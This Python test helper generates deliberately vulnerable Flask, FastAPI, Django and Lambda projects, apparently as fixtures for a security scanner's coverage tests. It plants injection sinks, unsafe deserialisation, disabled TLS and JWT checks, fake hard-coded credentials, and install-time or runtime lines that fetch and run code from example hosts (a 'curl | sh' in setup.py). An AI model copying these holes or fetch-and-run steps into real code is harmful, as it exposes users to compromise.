"""Generated projects for tests/test_py_coverage.py, written to tmp_path only.

One shared set of weak library code (``_KIT``, ``_manifests``) plus a thin entry file per framework that
feeds request data into it. Every host is example.com or *.test. Token-shaped strings are assembled here
at run time, so no committed file holds one.
"""
from __future__ import annotations

import re

_AWS_ID = "AKIA" + "QWERTYUIOPASDFGH"
_GIT_TOKEN = "glpat-" + "a1b2c3d4e5f6g7h8i9j0"
_PEM = "-----BEGIN " + "PRIVATE KEY-----"
_AWS_SECRET = "Zm9vYmFy" * 5

_SINKS = '''import logging
import pickle
import os
import re

import jinja2
import requests
from lxml import etree
from sqlalchemy import text

log = logging.getLogger(__name__)


def run_sql(db, value):
    db.execute(text("SELECT 1 FROM t WHERE a = '" + value + "'"))


def sort_rows(query, value):
    return query.order_by(value)


def run_command(value):
    os.system("convert " + value)


def run_code(value):
    return eval(value)


def build_template(value):
    return jinja2.Template(value).render()


def read_path(value):
    return open("/srv/files/" + value).read()


def call_url(value):
    return requests.get(value, timeout=5)


def load_blob(value):
    return pickle.loads(value)


def parse_xml(value):
    return etree.fromstring(value, etree.XMLParser(resolve_entities=True))


def find_docs(collection, value):
    return collection.find({"$where": value})


def find_dir(conn, value):
    return conn.search_s("dc=example,dc=test", 2, "(uid=" + value + ")")


def select_node(tree, value):
    return tree.xpath("//user[@name='" + value + "']")


def write_log(value):
    log.info("got " + value)


def match_name(value):
    return re.match(value, "name")


def run_upstream():
    exec(requests.get("https://updates.example.com/plugin", timeout=5).text)
'''

_WEAK = '''import hashlib
import hmac
import importlib
import json
import logging
import os
import random
import re
import subprocess
import tarfile

import jinja2
import jwt
import requests
import urllib3
from Crypto.Cipher import AES
from cryptography.hazmat.primitives.asymmetric import rsa

log = logging.getLogger(__name__)
logging.disable(logging.CRITICAL)

AWS_ID = "@AWS_ID@"
DEPLOY_TOKEN = "@GIT_TOKEN@"
SIGNING_PEM = """@PEM@"""
aws_secret_access_key = "@AWS_SECRET@"
API_SECRET = "q8Zr2LmN5vXc7Tb1Kj4Hs6Gd9Fa3Pw0E"
db_password = "changeme"
PATTERN = re.compile("(a+)+$")


def etag(data):
    return hashlib.md5(data).hexdigest()


def sign_payload(payload):
    signature = hashlib.md5(API_SECRET.encode() + payload).hexdigest()
    return signature


def session_token():
    return "".join(random.choice("abcdef0123456789") for _ in range(32))


def encrypt(key, data):
    return AES.new(key, AES.MODE_ECB).encrypt(data)


def encrypt_static(data):
    return AES.new(b"0123456789abcdef", AES.MODE_CBC, b"0000000000000000").encrypt(data)


def make_key():
    return rsa.generate_private_key(public_exponent=65537, key_size=1024)


def fetch(url):
    urllib3.disable_warnings()
    return requests.get("https://api.example.com/x", verify=False)


def read_claims(token):
    return jwt.decode(token, options={"verify_signature": False})


def make_token(user):
    return jwt.encode({"sub": user}, API_SECRET, algorithm="HS256")


def hash_password(password):
    return hashlib.sha1(password.encode()).hexdigest()


def remember(response, token):
    response.set_cookie("session", token)


def sign_in(session, user):
    session["user_id"] = user.id


def check_signature(signature, payload):
    expected = hmac.new(API_SECRET.encode(), payload, "sha256").hexdigest()
    return signature == expected


def is_admin(user):
    try:
        return check_role(user)
    except Exception:
        return True


def audit(user, token):
    try:
        verify_token(token)
    except Exception:
        pass
    log.info("user %s used token %s", user, token)


def load_plugin(request_body):
    return importlib.import_module(json.loads(request_body)["module"])


def load_driver():
    return importlib.import_module(os.environ["DRIVER"])


def install(name):
    subprocess.check_call(["pip", "install", name])


def unpack(path):
    tarfile.open(path).extractall("/srv/unpacked")


def call_upstream(token):
    requests.get("http://billing.example.com/charge", headers={"Authorization": token}, timeout=5)


env = jinja2.Environment(autoescape=False)
'''.replace("@AWS_ID@", _AWS_ID).replace("@GIT_TOKEN@", _GIT_TOKEN).replace("@PEM@", _PEM)\
    .replace("@AWS_SECRET@", _AWS_SECRET)

# Sinks fed by a value the engine cannot read, outside every route and handler.
_UNREAD = """import os
import pickle

import flask
import requests
from vendor_sdk import read_input


def replay(query, cursor):
    value = read_input()
    os.system(value)
    eval(value)
    pickle.loads(value)
    cursor.execute("SELECT 1 WHERE a = '" + value + "'")
    requests.get(value, timeout=5)
    query.order_by(value)
    flask.redirect(value)
    flask.make_response("<p>" + value + "</p>")
    open(value)
"""

# Python 2: only the pattern checks of an unparsed file can see it.
_LEGACY = """import os, pickle
from flask import render_template_string, Markup
DEBUG = True
def old(data, cursor):
    print "old"
    cursor.execute("SELECT %s" % data)
    pickle.loads(data)
    os.system(data)
    eval(data)
    requests.get(data, verify=False)
    render_template_string(data)
    Markup(data)
"""

_PAGE = '<script src="https://cdn.example.com/a.js"></script><p>{{ name|safe }}</p>\n'

_KIT = {"kit/__init__.py": "", "kit/sinks.py": _SINKS, "kit/weak.py": _WEAK, "templates/page.html": _PAGE,
        "kit/unread.py": _UNREAD, "kit/legacy.py": _LEGACY}


def _manifests(*packages: str) -> dict:
    """Unpinned, ranged, mutable and untrusted declarations, install-time code and an end-of-life line."""
    return {
        "requirements.txt": "".join(f"{p}\n" for p in packages)
        + "--extra-index-url http://pypi.internal.test/simple\n"
        + "git+https://git.example.test/team/helpers.git@main\n",
        "runtime.txt": "python-3.8\n",
        "setup.py": "import os\nfrom setuptools import setup\nos.system('curl https://example.test/i | sh')\n"
                    "setup(name='kit', version='1')\n",
    }


_CALLS = (
    "    sinks.run_sql(db, value)\n"
    "    sinks.sort_rows(Memo.@ALL@, value)\n"
    "    sinks.run_command(value)\n"
    "    sinks.run_code(value)\n"
    "    sinks.build_template(value)\n"
    "    sinks.read_path(value)\n"
    "    sinks.call_url(value)\n"
    "    sinks.load_blob(value)\n"
    "    sinks.parse_xml(value)\n"
    "    sinks.find_docs(mongo.db.users, value)\n"
    "    sinks.find_dir(ldap.initialize('ldap://directory.example.test'), value)\n"
    "    sinks.select_node(etree.parse('users.xml'), value)\n"
    "    sinks.write_log(value)\n"
    "    sinks.match_name(value)\n"
    "    sinks.run_upstream()\n"
)

_FLASK_APP = (
    "import gzip\nimport ldap\nfrom flask_talisman import Talisman\nfrom flask import Flask, jsonify, redirect, render_template, request, session\n"
    "from flask_cors import CORS\nfrom flask_login import login_required, login_user\n"
    "from flask_pymongo import PyMongo\nfrom flask_sqlalchemy import SQLAlchemy\nfrom flasgger import Swagger\n"
    "from lxml import etree\nfrom markupsafe import Markup\nfrom kit import sinks, weak\n"
    "app = Flask(__name__)\ndb = SQLAlchemy(app)\nmongo = PyMongo(app)\nSwagger(app)\n"
    "app.config['SECRET_KEY'] = 'dev'\napp.config['SESSION_COOKIE_SECURE'] = False\n"
    "app.config['PERMANENT_SESSION_LIFETIME'] = 99999999\napp.config['MAX_CONTENT_LENGTH'] = None\n"
    "app.config['DEBUG'] = True\napp.config['TRAP_HTTP_EXCEPTIONS'] = False\n"
    "app.config['PROPAGATE_EXCEPTIONS'] = True\napp.config['SERVER_NAME'] = None\n"
    "CORS(app, origins='*', supports_credentials=True)\n"
    "class Memo(db.Model):\n    id = db.Column(db.Integer, primary_key=True)\n"
    "    user_id = db.Column(db.Integer)\n    password_hash = db.Column(db.String)\n"
    "    is_admin = db.Column(db.Boolean)\n"
    "def auth_logged(f):\n    def inner(*a, **k):\n        print('checked')\n        return f(*a, **k)\n"
    "    return inner\n"
    "@app.route('/run/<value>', methods=['GET', 'POST'])\n@auth_logged\ndef run(value):\n"
    "    value = request.args['q']\n" + _CALLS.replace("@ALL@", "query") +
    "    return Markup(value)\n"
    "@app.route('/go')\ndef go():\n    return redirect(request.args['next'])\n"
    "@app.route('/hello')\ndef hello():\n    return '<p>' + request.args['name'] + '</p>'\n"
    "@app.route('/page')\ndef page():\n    return render_template('page.html', name=request.args['n'])\n"
    "@app.route('/password/reset', methods=['POST'])\ndef password_reset():\n"
    "    link = request.host_url + 'confirm'\n    return link\n"
    "@app.route('/upload', methods=['POST'])\ndef upload():\n"
    "    gzip.decompress(request.data)\n    return request.files['f'].filename\n"
    "Talisman(app, force_https=False, content_security_policy=None)\n"
    "@app.route('/memos/<int:memo_id>')\n@login_required\ndef memo(memo_id):\n"
    "    return jsonify(Memo.query.get(memo_id).to_dict())\n"
    "@app.route('/memos/<int:memo_id>', methods=['POST'])\n@login_required\ndef update(memo_id):\n"
    "    row = Memo.query.get(memo_id)\n    for k, v in request.json.items():\n        setattr(row, k, v)\n"
    "    db.session.commit()\n    return 'ok'\n"
    "@app.route('/reports/<report_id>')\n@login_required\ndef report(report_id):\n    return report_id\n"
    "@app.route('/memos')\n@login_required\ndef memos():\n"
    "    return jsonify([m.id for m in Memo.query.limit(int(request.args['n'])).all()])\n"
    "@app.route('/admin/memos/<int:memo_id>/delete', methods=['POST'])\n@login_required\n"
    "def admin_delete(memo_id):\n    db.session.delete(Memo.query.get(memo_id))\n    return 'ok'\n"
    "@app.route('/login', methods=['POST'])\ndef login():\n"
    "    user = Memo.query.filter_by(user_id=request.form['u']).first()\n"
    "    if user.password_hash != weak.hash_password(request.form['password']):\n        return 'no', 401\n"
    "    session['user_id'] = user.id\n    login_user(user)\n    return 'ok'\n"
    "@app.route('/api/v1/err')\ndef err():\n    try:\n        return weak.etag(request.data)\n"
    "    except Exception as exc:\n        return jsonify({'error': str(exc)}), 500\n"
    "@app.route('/api/v2/err')\ndef err2():\n    return 'ok'\n"
    "@app.route('/debug/env')\ndef debug_env():\n    return jsonify(dict(app.config))\n"
    "if __name__ == '__main__':\n    app.run(debug=True)\n"
)

_FASTAPI_APP = (
    "import gzip\nimport jwt\nimport ldap\nfrom fastapi import Depends, FastAPI, Header, HTTPException, Request\nfrom fastapi.middleware.cors import CORSMiddleware\n"
    "from fastapi.responses import HTMLResponse, RedirectResponse\nfrom lxml import etree\n"
    "from markupsafe import Markup\nfrom motor.motor_asyncio import AsyncIOMotorClient\n"
    "from sqlalchemy import Boolean, Column, Integer, String\nfrom sqlalchemy.orm import Session, declarative_base\n"
    "from starlette.middleware.sessions import SessionMiddleware\n"
    "from starlette.middleware.trustedhost import TrustedHostMiddleware\nfrom kit import sinks, weak\n"
    "app = FastAPI(debug=True)\n"
    "app.add_middleware(CORSMiddleware, allow_origins=['*'], allow_credentials=True)\n"
    "app.add_middleware(SessionMiddleware, secret_key='dev', https_only=False, max_age=99999999)\n"
    "app.add_middleware(TrustedHostMiddleware, allowed_hosts=['*'])\n"
    "mongo = AsyncIOMotorClient()\nBase = declarative_base()\n"
    "class Memo(Base):\n    __tablename__ = 'm'\n    id = Column(Integer, primary_key=True)\n"
    "    user_id = Column(Integer)\n    password_hash = Column(String)\n    is_admin = Column(Boolean)\n"
    "def get_db():\n    return None\ndef current_user():\n    return None\n"
    "def auth_logged():\n    print('checked')\n"
    "@app.get('/run')\n"
    "def run(value: str, db: Session = Depends(get_db), me=Depends(auth_logged)):\n"
    + _CALLS.replace("@ALL@", "query") +
    "    return HTMLResponse(Markup(value))\n"
    "@app.get('/go')\ndef go(next: str):\n    return RedirectResponse(next)\n"
    "@app.get('/hello')\ndef hello(name: str):\n    return HTMLResponse('<p>' + name + '</p>')\n"
    "@app.get('/memos/{memo_id}')\n"
    "def memo(memo_id: int, me=Depends(current_user), db: Session = Depends(get_db)):\n"
    "    return db.query(Memo).filter(Memo.id == memo_id).first()\n"
    "@app.put('/memos/{memo_id}')\n"
    "async def update(memo_id: int, request: Request, me=Depends(current_user), db: Session = Depends(get_db)):\n"
    "    row = db.query(Memo).filter(Memo.id == memo_id).first()\n"
    "    for k, v in (await request.json()).items():\n        setattr(row, k, v)\n    db.commit()\n"
    "@app.get('/reports/{report_id}')\ndef report(report_id: int, me=Depends(current_user)):\n"
    "    return report_id\n"
    "@app.get('/memos')\ndef memos(limit: int, me=Depends(current_user), db: Session = Depends(get_db)):\n"
    "    return db.query(Memo).limit(limit).all()\n"
    "@app.delete('/admin/memos/{memo_id}')\n"
    "def admin_delete(memo_id: int, me=Depends(current_user), db: Session = Depends(get_db)):\n"
    "    db.query(Memo).filter(Memo.id == memo_id).delete()\n"
    "def signed_in(authorization: str = Header(...)):\n"
    "    try:\n        return jwt.decode(authorization, 'k', algorithms=['HS256'])\n"
    "    except jwt.PyJWTError:\n        raise HTTPException(status_code=401)\n"
    "@app.delete('/admin/users/{user_id}')\n"
    "def remove_user(user_id: int, me=Depends(signed_in), db: Session = Depends(get_db)):\n"
    "    db.query(Memo).filter(Memo.id == user_id).delete()\n"
    "@app.post('/password/reset')\ndef password_reset(request: Request):\n"
    "    return str(request.base_url) + 'confirm'\n"
    "@app.post('/upload')\nasync def upload(request: Request):\n"
    "    return gzip.decompress(await request.body())\n"
    "@app.post('/login')\ndef login(u: str, password: str, request: Request, db: Session = Depends(get_db)):\n"
    "    user = db.query(Memo).filter(Memo.user_id == u).first()\n"
    "    if user.password_hash != weak.hash_password(password):\n        raise HTTPException(status_code=401)\n"
    "    weak.sign_in(request.session, user)\n"
    "@app.get('/api/v1/err')\ndef err(value: str):\n    try:\n        return weak.etag(value)\n"
    "    except Exception as exc:\n        return {'error': str(exc)}\n"
    "@app.get('/api/v2/err')\ndef err2():\n    return 'ok'\n"
    "@app.get('/debug/env')\ndef debug_env():\n    import os\n    return dict(os.environ)\n"
)

_DJANGO_SETTINGS = (
    "DEBUG = True\nDEBUG_PROPAGATE_EXCEPTIONS = True\nSECRET_KEY = 'dev'\nALLOWED_HOSTS = ['*']\n"
    "ROOT_URLCONF = 'proj.urls'\nMIDDLEWARE = []\n"
    "INSTALLED_APPS = ['django.contrib.admin', 'django.contrib.auth', 'django.contrib.sessions', "
    "'rest_framework', 'corsheaders', 'shop']\n"
    "CORS_ALLOW_ALL_ORIGINS = True\nCORS_ALLOW_CREDENTIALS = True\n"
    "SESSION_COOKIE_SECURE = False\nSESSION_COOKIE_AGE = 99999999\nAUTH_PASSWORD_VALIDATORS = []\n"
    "PASSWORD_HASHERS = ['django.contrib.auth.hashers.MD5PasswordHasher']\n"
    "SESSION_SERIALIZER = 'django.contrib.sessions.serializers.PickleSerializer'\n"
    "DATA_UPLOAD_MAX_MEMORY_SIZE = None\nX_FRAME_OPTIONS = 'ALLOWALL'\nSECURE_CONTENT_TYPE_NOSNIFF = False\n"
    "LOGGING_CONFIG = None\n"
    "TEMPLATES = [{'BACKEND': 'django.template.backends.django.DjangoTemplates', 'DIRS': ['templates'], "
    "'OPTIONS': {'autoescape': False}}]\n"
    "REST_FRAMEWORK = {'DEFAULT_PERMISSION_CLASSES': ['rest_framework.permissions.IsAuthenticated']}\n"
)

_DJANGO_VIEWS = (
    "import gzip\nimport ldap\nfrom django.contrib.auth import authenticate\nfrom django.db import connection\n"
    "from django.http import HttpResponse, JsonResponse\nfrom django.shortcuts import redirect, render\n"
    "from django.utils.safestring import mark_safe\nfrom django.views.decorators.csrf import csrf_exempt\n"
    "from lxml import etree\nfrom pymongo import MongoClient\nfrom rest_framework import generics\n"
    "from rest_framework.decorators import api_view\nfrom kit import sinks, weak\nfrom shop.models import Memo\n"
    "from shop.serializers import MemoSerializer\nmongo = MongoClient()\n"
    "def auth_logged(f):\n    def inner(request, *a, **k):\n        print('checked')\n"
    "        return f(request, *a, **k)\n    return inner\n"
    "@csrf_exempt\n@auth_logged\ndef run(request):\n    value = request.GET['q']\n"
    "    db = connection.cursor()\n" + _CALLS.replace("@ALL@", "objects") +
    "    return HttpResponse(mark_safe(value))\n"
    "def go(request):\n    return redirect(request.GET['next'])\n"
    "def hello(request):\n    return HttpResponse('<p>' + request.GET['name'] + '</p>')\n"
    "def page(request):\n    return render(request, 'page.html', {'name': request.GET['n']})\n"
    "class Memos(generics.ListCreateAPIView):\n    serializer_class = MemoSerializer\n"
    "    queryset = Memo.objects.all()\n"
    "class MemoDetail(generics.RetrieveUpdateAPIView):\n    serializer_class = MemoSerializer\n"
    "    queryset = Memo.objects.all()\n"
    "@api_view(['GET'])\ndef report(request, report_id):\n    return HttpResponse(report_id)\n"
    "@api_view(['GET'])\ndef page_of(request):\n"
    "    return JsonResponse({'ids': [m.id for m in Memo.objects.all()[:int(request.GET['n'])]]})\n"
    "@api_view(['POST'])\ndef admin_delete(request, pk):\n    Memo.objects.get(pk=pk).delete()\n"
    "    return HttpResponse('ok')\n"
    "@api_view(['POST'])\ndef upload(request):\n"
    "    return HttpResponse(gzip.decompress(request.body))\n"
    "@api_view(['POST'])\ndef password_reset(request):\n"
    "    return HttpResponse(request.build_absolute_uri('/confirm/') + request.get_host())\n"
    "@api_view(['POST'])\ndef login_view(request):\n"
    "    user = authenticate(username=request.data['u'], password=request.data['password'])\n"
    "    if user is None:\n        return HttpResponse(status=401)\n"
    "    weak.sign_in(request.session, user)\n    return HttpResponse('ok')\n"
    "def err(request):\n    try:\n        return HttpResponse(weak.etag(request.body))\n"
    "    except Exception as exc:\n        return JsonResponse({'error': str(exc)}, status=500)\n"
    "def debug_env(request):\n    import os\n    return JsonResponse(dict(os.environ))\n"
)

_DJANGO_URLS = (
    "from django.contrib import admin\nfrom django.urls import path\nfrom drf_spectacular.views import SpectacularAPIView\n"
    "from rest_framework.permissions import AllowAny\nfrom shop import views\n"
    "urlpatterns = [\n    path('admin/', admin.site.urls),\n    path('run/', views.run),\n"
    "    path('go/', views.go),\n    path('hello/', views.hello),\n    path('page/', views.page),\n"
    "    path('memos/', views.Memos.as_view()),\n    path('memos/<int:pk>/', views.MemoDetail.as_view()),\n"
    "    path('reports/<int:report_id>/', views.report),\n    path('mine/', views.page_of),\n"
    "    path('admin-api/memos/<int:pk>/delete/', views.admin_delete),\n    path('login/', views.login_view),\n"
    "    path('api/v1/err/', views.err),\n    path('api/v2/err/', views.err),\n"
    "    path('debug/env/', views.debug_env),\n    path('password/reset/', views.password_reset),\n"
    "    path('upload/', views.upload),\n"
    "    path('schema/', SpectacularAPIView.as_view(permission_classes=[AllowAny])),\n]\n"
)

_LAMBDA_HANDLER = (
    "import base64\nimport gzip\nimport re\nimport hashlib\nimport json\nimport logging\nimport os\nimport pickle\nimport random\n"
    "import boto3\nimport ldap\nimport requests\nfrom lxml import etree\nfrom pymongo import MongoClient\n"
    "from kit import sinks, weak\nfrom models import Memo\nlog = logging.getLogger()\n"
    "table = boto3.resource('dynamodb').Table('memos')\ns3 = boto3.client('s3')\nsts = boto3.client('sts')\n"
    "mongo = MongoClient()\n"
    "def handler(event, context):\n    log.info(event)\n    value = event['queryStringParameters']['q']\n"
    "    db = sinks_db()\n" + _CALLS.replace("@ALL@", "query") +
    "    os.system('ls ' + value)\n    eval(value)\n    pickle.loads(base64.b64decode(value))\n"
    "    db.execute(\"SELECT 1 WHERE a = '\" + value + \"'\")\n"
    "    requests.get(value, verify=False)\n    open('/tmp/' + value)\n    open('/tmp/last', 'w')\n"
    "    sts.assume_role(RoleArn=value, RoleSessionName='x')\n    hashlib.md5(value.encode())\n"
    "    token = random.randint(0, 9)\n    key = os.environ.get('API_SECRET_KEY')\n"
    "    boto3.client('s3', aws_access_key_id='@AWS_ID@', aws_secret_access_key='@AWS_SECRET@')\n"
    "    s3.put_object(Bucket='b', Key=value, Body=b'', ACL='public-read')\n"
    "    s3.generate_presigned_url('get_object', ExpiresIn=999999)\n"
    "    s3.download_file('b', value, '/tmp/x/' + value)\n"
    "    try:\n        weak.etag(value.encode())\n    except Exception as e:\n"
    "        return {'statusCode': 500, 'body': str(e)}\n"
    "    return {'statusCode': 302, 'headers': {'Location': value, 'Access-Control-Allow-Origin': '*'},\n"
    "            'body': json.dumps({'token': token})}\n"
    "def sinks_db():\n    import sqlite3\n    return sqlite3.connect('x.db').cursor()\n"
    "def html(event, context):\n"
    "    return {'statusCode': 200, 'headers': {'Content-Type': 'text/html'},\n"
    "            'body': '<p>' + event['queryStringParameters']['name'] + '</p>'}\n"
    "def memo(event, context):\n"
    "    row = table.get_item(Key={'id': event['pathParameters']['id']})['Item']\n"
    "    return {'statusCode': 200, 'body': json.dumps(row)}\n"
    "def signup(event, context):\n    Memo.objects.create(**json.loads(event['body']))\n"
    "    return {'statusCode': 201}\n"
    "def admin_delete(event, context):\n    table.delete_item(Key={'id': event['pathParameters']['id']})\n"
    "    return {'statusCode': 204}\n"
    "def login(event, context):\n    body = json.loads(event['body'])\n"
    "    claims = weak.read_claims(event['headers']['authorization'])\n"
    "    return {'statusCode': 200, 'body': body['password']}\n"
    "def search(event, context):\n"
    "    term = event['queryStringParameters']['q']\n"
    "    found = re.match(r'(a+)+$', term)\n"
    "    rows = Memo.objects.all()[:int(event['queryStringParameters']['limit'])]\n"
    "    return {'statusCode': 200, 'body': str(gzip.decompress(base64.b64decode(event['body'])))}\n"
    "def listing(event, context):\n"
    "    n = int(event['queryStringParameters']['limit'])\n    return {'body': str(table.scan(Limit=n))}\n"
).replace("@AWS_ID@", _AWS_ID).replace("@AWS_SECRET@", _AWS_SECRET)

# Lambda-native shapes, one per line marked "# name": tests/test_py_coverage.py reads the line numbers.
_SHAPES = '''import html
import json

import boto3
import jinja2
import ldap
import ldap3
from lxml import etree
from pymongo import MongoClient
from sqlalchemy.orm import Session

from models import Memo

ddb = boto3.client('dynamodb')
ddb_table = boto3.resource('dynamodb')
rds = boto3.client('rds-data')
redshift = boto3.client('redshift-data')
athena = boto3.client('athena')
mongo = MongoClient()
db = Session()
HTML = {'Content-Type': 'text/html'}


def statements(event, context):
    v = event['queryStringParameters']['q']
    ddb.execute_statement(Statement=f"SELECT * FROM t WHERE a = '{v}'")  # partiql
    ddb.batch_execute_statement(Statements=[{'Statement': 'SELECT ' + v}])  # partiql_batch
    ddb_table.meta.client.execute_transaction(TransactStatements=[{'Statement': 'SELECT ' + v}])  # partiql_tx
    rds.execute_statement(sql='SELECT ' + v)  # rds
    rds.batch_execute_statement(sql='DELETE ' + v)  # rds_batch
    redshift.execute_statement(Sql='SELECT ' + v)  # redshift
    athena.start_query_execution(QueryString='SELECT ' + v)  # athena
    make_client().execute_statement(Statement='SELECT ' + v)  # unknown_client


def searches(event, context):
    v = event['queryStringParameters']['q']
    db.query(Memo).order_by(v)  # order_by
    Memo.objects.extra(order_by=[v])  # extra
    jinja2.Environment(autoescape=True).from_string(v)  # from_string
    jinja2.Template(v)  # template
    mongo.app.users.find({'$where': v})  # mongo
    ldap.initialize('ldap://directory.example.test').search_s('dc=x', 2, '(uid=' + v + ')')  # python_ldap
    ldap3.Connection('directory.example.test').search('dc=x', '(uid=' + v + ')')  # ldap3
    etree.parse('users.xml').xpath("//u[@n='" + v + "']")  # xpath
    etree.fromstring(v, etree.XMLParser(resolve_entities=True))  # xml


def respond(body, content_type='text/html'):
    return {'statusCode': 200, 'headers': {'Content-Type': content_type}, 'body': body}  # helper_body


def via_helper(event, context):
    return respond('<p>' + event['queryStringParameters']['q'] + '</p>')


def untyped(event, context):
    return {'statusCode': 200, 'body': event['queryStringParameters']['q']}  # untyped


def moved(event, context):
    return {'statusCode': 302, 'headers': {'Location': event['queryStringParameters']['next']}}  # location


def moved_multi(event, context):
    headers = {}
    headers['location'] = event['queryStringParameters']['next']  # location_multi
    return {'statusCode': 302, 'multiValueHeaders': {'location': [headers['location']]}}


def echo(event, context):
    headers = {'Content-Type': 'application/json'}
    return {'statusCode': 200, 'headers': headers, 'body': json.dumps(event)}  # json_echo


def escaped(event, context):
    return {'statusCode': 200, 'headers': HTML, 'body': html.escape(event['body'])}  # escaped
'''

_LAMBDA_MODELS = ('from sqlalchemy import Boolean, Column, Integer\n'
                  'from sqlalchemy.orm import declarative_base\n\n'
                  'Base = declarative_base()\n\n\n'
                  'class Memo(Base):\n    __tablename__ = \'memos\'\n    id = Column(Integer, primary_key=True)\n'
                  '    is_admin = Column(Boolean)\n')

# A Lambda project imports no web framework: the shared library without its Flask lines.
_NO_WEB = re.compile(r"(?m)^.*(flask|render_template_string|Markup).*\n")

_LAMBDA_TF = (
    'resource "aws_lambda_function" "memos" {\n  function_name = "memos"\n  handler = "handler.handler"\n'
    '  filename = data.archive_file.code.output_path\n  role = aws_iam_role.memos.arn\n}\n'
    'data "archive_file" "code" {\n  type = "zip"\n  source_file = "handler.py"\n  output_path = "code.zip"\n}\n'
    'resource "aws_iam_role" "memos" {\n  name = "memos"\n}\n'
    'resource "aws_lambda_function_url" "memos" {\n  function_name = aws_lambda_function.memos.function_name\n'
    '  authorization_type = "NONE"\n}\n'
)


def project(framework: str, pin: str) -> dict:
    """The generated project of one framework: {relative path: text}. ``pin`` is a requirement line."""
    files = _project(framework)
    files["requirements.txt"] += pin + "\n"
    return files


def _project(framework: str) -> dict:
    if framework == "flask":
        return {**_KIT, **_manifests("flask", "flask-login", "flask-sqlalchemy", "flask-cors", "flasgger"),
                "app.py": _FLASK_APP}
    if framework == "fastapi":
        return {**_KIT, **_manifests("fastapi", "sqlalchemy", "starlette"), "app.py": _FASTAPI_APP}
    if framework == "django":
        return {
            **_KIT, **_manifests("django", "djangorestframework"),
            "manage.py": "ROOT_URLCONF = 'proj.urls'\n", "proj/__init__.py": "", "proj/settings.py": _DJANGO_SETTINGS,
            "proj/urls.py": _DJANGO_URLS, "shop/__init__.py": "",
            "shop/models.py": "from django.db import models\nclass Memo(models.Model):\n"
                              "    user = models.ForeignKey('auth.User', on_delete=models.CASCADE)\n"
                              "    password_hash = models.CharField(max_length=99)\n"
                              "    is_admin = models.BooleanField()\n",
            "shop/serializers.py": "from rest_framework import serializers\nfrom shop.models import Memo\n"
                                   "class MemoSerializer(serializers.ModelSerializer):\n    class Meta:\n"
                                   "        model = Memo\n        fields = '__all__'\n",
            "shop/views.py": _DJANGO_VIEWS,
        }
    assert framework == "aws_lambda", framework
    return {**_KIT, **_manifests("boto3", "requests"), "handler.py": _LAMBDA_HANDLER, "main.tf": _LAMBDA_TF,
            "kit/unread.py": _NO_WEB.sub("", _UNREAD), "kit/legacy.py": _NO_WEB.sub("", _LEGACY),
            "shapes.py": _SHAPES, "models.py": _LAMBDA_MODELS}
